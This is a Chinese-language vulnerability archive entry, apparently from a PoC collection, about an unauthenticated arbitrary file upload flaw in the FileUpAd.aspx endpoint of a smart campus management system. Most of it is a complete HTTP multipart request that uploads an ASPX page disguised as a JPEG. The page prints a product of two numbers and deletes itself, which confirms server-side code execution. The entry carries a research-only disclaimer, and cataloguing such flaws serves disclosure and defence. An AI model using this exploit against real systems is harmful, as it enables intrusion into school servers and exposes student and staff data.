---
title: 银达云创 智慧校园管理系统 FileUpAd.aspx 未授权 任意文件上传漏洞
cve: ''
severity: 严重
type: ''
vendor: ''
product: 智慧校园管理系统
published: '2024-08-15'
poc: Public
language: http
source: https://poc.shuziguanxing.com/#/publicIssueInfo#issueId=12308
biupoc_url: https://poc.biu.life/ti/u3HQvNdJOJ0ryp_j_H2T7MzipfDhz4wwSTEEjryaKVcCU7-SntsEAoWheyiS62aVysm7Wf-v0hOex13mQNmK6FUYUzC_gcG4-gpAOIQ3ZSoPS2H6K0S48qwLB7czWgP5Zug9FBHR_sMzAPegNxZD3eY
references: []
---

# 银达云创 智慧校园管理系统 FileUpAd.aspx 未授权 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/u3HQvNdJOJ0ryp_j_H2T7MzipfDhz4wwSTEEjryaKVcCU7-SntsEAoWheyiS62aVysm7Wf-v0hOex13mQNmK6FUYUzC_gcG4-gpAOIQ3ZSoPS2H6K0S48qwLB7czWgP5Zug9FBHR_sMzAPegNxZD3eY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **影响产品**：智慧校园管理系统
- **收录日期**：2024-08-15
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```http
POST /Module/FileUpPage/FileUpAd.aspx?file_tmid=bdkx HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 261
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarycqjvycfx
Cookie: ASP.NET_SessionId=vzlx4yv4akq1pzpzzkeumwqg
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

------WebKitFormBoundarycqjvycfx
Content-Disposition: form-data; name="File1"; filename="bdkx.aspx"
Content-Type: image/jpeg

<%@Page Language="C#"%>
<%Response.Write(40350*43697);System.IO.File.Delete(Request.PhysicalPath);%>
------WebKitFormBoundarycqjvycfx--
```

独立文件：[`pocs/2024/2024_银达云创-智慧校园管理系统-fileupad-aspx-未授权-任意文件上传漏洞.http`](../../pocs/2024/2024_银达云创-智慧校园管理系统-fileupad-aspx-未授权-任意文件上传漏洞.http)


## 参考链接

- 来源：https://poc.shuziguanxing.com/#/publicIssueInfo#issueId=12308
- 无
